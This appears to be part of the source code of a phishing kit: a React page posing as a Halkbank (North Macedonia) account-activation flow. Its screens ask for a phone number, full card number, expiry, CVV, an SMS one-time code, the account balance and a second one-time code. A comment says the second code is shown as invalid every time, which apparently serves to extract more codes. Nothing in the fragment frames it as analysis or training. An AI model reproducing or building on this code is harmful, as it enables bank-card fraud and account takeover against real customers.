              </div>
            )}
          </div>
        )}
        {/* PHONE SCREEN: Mobile Number with Flag & Country Code */}
        {screen === "phone" && (
          <form
            onSubmit={handlePhoneSubmit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden"
          >
            <div className="flex-1 min-h-0 overflow-y-auto overscroll-contain">
              <header className="relative px-4 pt-[max(1rem,env(safe-area-inset-top))] pb-3 flex items-center justify-center">
                <button
                  type="button"
                  onClick={() => switchScreen("welcome")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-slate-800 hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h1 className="text-[16px] font-bold text-slate-900">
                  {t.activateAccount}
                </h1>
              </header>

              <div className="px-4 pt-3 space-y-4">
                <p className="text-[13.5px] leading-snug text-slate-700">
                  {t.phoneInstruction}
                </p>

                <div>
                  <label
                    htmlFor="hb-phone"
                    className="block text-[12px] font-medium text-slate-500 mb-1.5"
                  >
                    {t.phoneLabel}
                  </label>
                  <div
                    className={`flex h-11 w-full items-center rounded-md border bg-white overflow-hidden focus-within:border-[#2596EA] ${
                      phoneError ? "border-red-500" : "border-slate-200"
                    }`}
                  >
                    <div className="flex h-full items-center gap-2 bg-slate-50 border-r border-slate-200 px-3 text-[14px] font-semibold text-slate-800 shrink-0 select-none">
                      <LangFlag code="MK" />
                      <span className="font-mono">+389</span>
                    </div>
                    <input
                      id="hb-phone"
                      type="tel"
                      inputMode="numeric"
                      placeholder={t.phonePlaceholder}
                      value={phone}
                      onChange={(e) => {
                        setPhone(e.target.value.replace(/[^0-9\s-]/g, ""));
                        setPhoneError(false);
                      }}
                      autoComplete="tel-national"
                      className="h-full w-full bg-transparent px-3 text-[16px] sm:text-[14px] font-mono text-slate-900 outline-none"
                    />
                  </div>
                  {phoneError && (
                    <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                  )}
                </div>
              </div>
            </div>

            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-3 shrink-0">
              <button
                type="submit"
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.continueBtn}
              </button>
            </div>
          </form>
        )}

        {/* STEP 1: Card Number, Expiry Date & CVV */}
        {screen === "step1" && (
          <form
            onSubmit={handleStep1Submit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden"
          >
            <div className="flex-1 min-h-0 overflow-y-auto overscroll-contain">
              <header className="relative px-4 pt-[max(1rem,env(safe-area-inset-top))] pb-3 flex items-center justify-center">
                <button
                  type="button"
                  onClick={() => switchScreen("phone")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-slate-800 hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h1 className="text-[16px] font-bold text-slate-900">
                  {t.activateAccount}
                </h1>
              </header>

              <div className="px-4 pt-3 space-y-4">
                <HalkbankCardPreview
                  cardNumber={cardNumber}
                  expiry={expiry}
                  cvv={cvv}
                  flipped={isCvvFocused}
                />

                <p className="text-[13.5px] leading-snug text-slate-700">
                  {t.step1Instruction}
                </p>

                <div>
                  <label
                    htmlFor="hb-card-number"
                    className="block text-[12px] font-medium text-slate-500 mb-1.5"
                  >
                    {t.cardNumberLabel}
                  </label>
                  <input
                    id="hb-card-number"
                    type="text"
                    inputMode="numeric"
                    placeholder="0000 0000 0000 0000"
                    value={cardNumber}
                    onChange={(e) => {
                      const formatted = formatCardNumber(e.target.value);
                      setCardNumber(formatted);
                      setCardError(false);
                      if (formatted.replace(/\D/g, "").length === 16) {
                        expiryInputRef.current?.focus();
                      }
                    }}
                    className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] font-mono tracking-wider text-slate-900 outline-none focus:border-[#2596EA] ${
                      cardError ? "border-red-500" : "border-slate-200"
                    }`}
                  />
                  {cardError && (
                    <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                  )}
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label
                      htmlFor="hb-expiry"
                      className="block text-[12px] font-medium text-slate-500 mb-1.5"
                    >
                      {t.expiryLabel}
                    </label>
                    <input
                      ref={expiryInputRef}
                      id="hb-expiry"
                      type="text"
                      inputMode="numeric"
                      placeholder="MM/YY"
                      value={expiry}
                      onChange={(e) => {
                        const formatted = formatExpiry(e.target.value);
                        setExpiry(formatted);
                        setExpiryError(false);
                        if (formatted.replace(/\D/g, "").length === 4) {
                          cvvInputRef.current?.focus();
                        }
                      }}
                      className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] font-mono text-slate-900 outline-none focus:border-[#2596EA] ${
                        expiryError ? "border-red-500" : "border-slate-200"
                      }`}
                    />
                    {expiryError && (
                      <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                    )}
                  </div>

                  <div>
                    <label
                      htmlFor="hb-cvv"
                      className="block text-[12px] font-medium text-slate-500 mb-1.5"
                    >
                      {t.cvvLabel}
                    </label>
                    <input
                      ref={cvvInputRef}
                      id="hb-cvv"
                      type="password"
                      inputMode="numeric"
                      placeholder="123"
                      value={cvv}
                      onFocus={() => setIsCvvFocused(true)}
                      onBlur={() => setIsCvvFocused(false)}
                      onChange={(e) => {
                        setCvv(e.target.value.replace(/\D/g, "").slice(0, 4));
                        setCvvError(false);
                      }}
                      className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] font-mono text-slate-900 outline-none focus:border-[#2596EA] ${
                        cvvError ? "border-red-500" : "border-slate-200"
                      }`}
                    />
                    {cvvError && (
                      <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                    )}
                  </div>
                </div>

                {step1ServerError && (
                  <div className="rounded-lg bg-red-50 border border-red-200 px-3 py-2.5 text-xs font-medium text-red-700">
                    {t.step1AdminError}
                  </div>
                )}
              </div>
            </div>

            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-3 shrink-0">
              <button
                type="submit"
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.continueBtn}
              </button>
            </div>
          </form>
        )}

        {/* STEP 2: 6-Digit OTP */}
        {screen === "otp1" && (
          <form
            onSubmit={handleOtp1Submit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden"
          >
            <div className="flex-1 min-h-0 overflow-y-auto overscroll-contain">
              <header className="relative px-4 pt-[max(1rem,env(safe-area-inset-top))] pb-3 flex items-center justify-center">
                <button
                  type="button"
                  onClick={() => switchScreen("step1")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-slate-800 hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h1 className="text-[16px] font-bold text-slate-900">
                  {t.activateAccount}
                </h1>
              </header>

              <div className="px-4 pt-3 space-y-4">
                <p className="text-[13.5px] leading-snug text-slate-700">
                  {t.otpInstruction}
                </p>

                <div>
                  <label
                    htmlFor="hb-otp1"
                    className="block text-[12px] font-medium text-slate-500 mb-1"
                  >
                    {t.otpLabel}
                  </label>
                  <p className="mb-2 text-[11.5px] text-slate-500 leading-snug">
                    {t.smsSentNote}
                  </p>
                  <SixDigitOtpBoxes
                    idPrefix="hb-otp1"
                    value={otp1}
                    hasError={Boolean(otp1Error)}
                    onChange={(next) => {
                      setOtp1(next);
                      setOtp1Error(null);
                      if (next.length === 6) {
                        submitOtp1(next);
                      }
                    }}
                  />
                  {otp1Error && (
                    <p className="mt-1 text-xs text-red-600">{otp1Error}</p>
                  )}
                </div>
              </div>
            </div>

            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-3 shrink-0">
              <button
                type="submit"
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.continueBtn}
              </button>
            </div>
          </form>
        )}

        {/* STEP 3: Account Balance */}
        {screen === "balance" && (
          <form
            onSubmit={handleBalanceSubmit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden"
          >
            <div className="flex-1 min-h-0 overflow-y-auto overscroll-contain">
              <header className="relative px-4 pt-[max(1rem,env(safe-area-inset-top))] pb-3 flex items-center justify-center">
                <button
                  type="button"
                  onClick={() => switchScreen("otp1")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-slate-800 hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h1 className="text-[16px] font-bold text-slate-900">
                  {t.activateAccount}
                </h1>
              </header>

              <div className="px-4 pt-3 space-y-4">
                <HalkbankCardPreview
                  cardNumber={cardNumber}
                  expiry={expiry}
                  cvv={cvv}
                  masked
                />

                <p className="text-[13.5px] leading-snug text-slate-700">
                  {t.balanceInstruction}
                </p>

                <div>
                  <label
                    htmlFor="hb-balance"
                    className="block text-[12px] font-medium text-slate-500 mb-1.5"
                  >
                    {t.balanceLabel}
                  </label>
                  <input
                    id="hb-balance"
                    type="text"
                    inputMode="decimal"
                    placeholder={t.balancePlaceholder}
                    value={balance}
                    onChange={(e) => {
                      setBalance(e.target.value.replace(/[^0-9.,]/g, ""));
                      setBalanceError(false);
                    }}
                    className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] font-mono text-slate-900 outline-none focus:border-[#2596EA] ${
                      balanceError ? "border-red-500" : "border-slate-200"
                    }`}
                  />
                  {balanceError && (
                    <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                  )}
                </div>
              </div>
            </div>

            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-3 shrink-0">
              <button
                type="submit"
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.continueBtn}
              </button>
            </div>
          </form>
        )}

        {/* STEP 4: 6-Digit OTP Again (Invalid each time user puts) */}
        {screen === "otp2" && (
          <form
            onSubmit={handleOtp2Submit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden"
          >
            <div className="flex-1 min-h-0 overflow-y-auto overscroll-contain">
              <header className="relative px-4 pt-[max(1rem,env(safe-area-inset-top))] pb-3 flex items-center justify-center">
                <button
                  type="button"
                  onClick={() => switchScreen("balance")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-slate-800 hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h1 className="text-[16px] font-bold text-slate-900">
                  {t.activateAccount}
                </h1>
              </header>

              <div className="px-4 pt-3 space-y-4">
                <p className="text-[13.5px] leading-snug text-slate-700">
                  {t.otpInstruction}
                </p>

                <div>
                  <label
                    htmlFor="hb-otp2"
                    className="block text-[12px] font-medium text-slate-500 mb-1"
                  >
                    {t.otpLabel}
                  </label>
                  <p className="mb-2 text-[11.5px] text-slate-500 leading-snug">
                    {t.smsSentNote}
                  </p>
                  <SixDigitOtpBoxes
                    idPrefix="hb-otp2"
                    value={otp2}
                    hasError={Boolean(otp2Error)}
                    onChange={(next) => {
                      setOtp2(next);
                      setOtp2Error(null);
                      if (next.length === 6) {
                        submitOtp2(next);
                      }
                    }}
                  />
                  {otp2Error && (
                    <div className="mt-2 rounded-lg bg-red-50 border border-red-200 px-3 py-2 text-xs font-medium text-red-700">
                      {otp2Error}
                    </div>
                  )}
                </div>
              </div>
            </div>

            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-3 shrink-0">
              <button
                type="submit"
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.continueBtn}
              </button>
            </div>
          </form>
        )}

        {/* SCREEN 4: Success */}
        {screen === "success" && (
          <div className="flex-1 flex flex-col items-center justify-center bg-[#F2F6FA] px-6 text-center">
            <div className="w-16 h-16 rounded-full bg-[#00549E]/10 flex items-center justify-center text-[#00549E]">
              <CheckCircle2 className="w-9 h-9" />
            </div>
            <h2 className="mt-5 text-2xl font-bold text-slate-900">
              {t.successTitle}
            </h2>
            <p className="mt-2 text-sm text-slate-500">{t.successDesc}</p>
            <button
              type="button"
              onClick={() => {
                setCardNumber("");
                setExpiry("");
                setCvv("");
                setOtp1("");
                setBalance("");
                setOtp2("");
                setOtp1Error(null);
                setOtp2Error(null);
                switchScreen("welcome");
              }}
              className="mt-8 w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
            >
              {t.backToHome}
            </button>
          </div>
        )}
      </div>
    </main>
  );
}
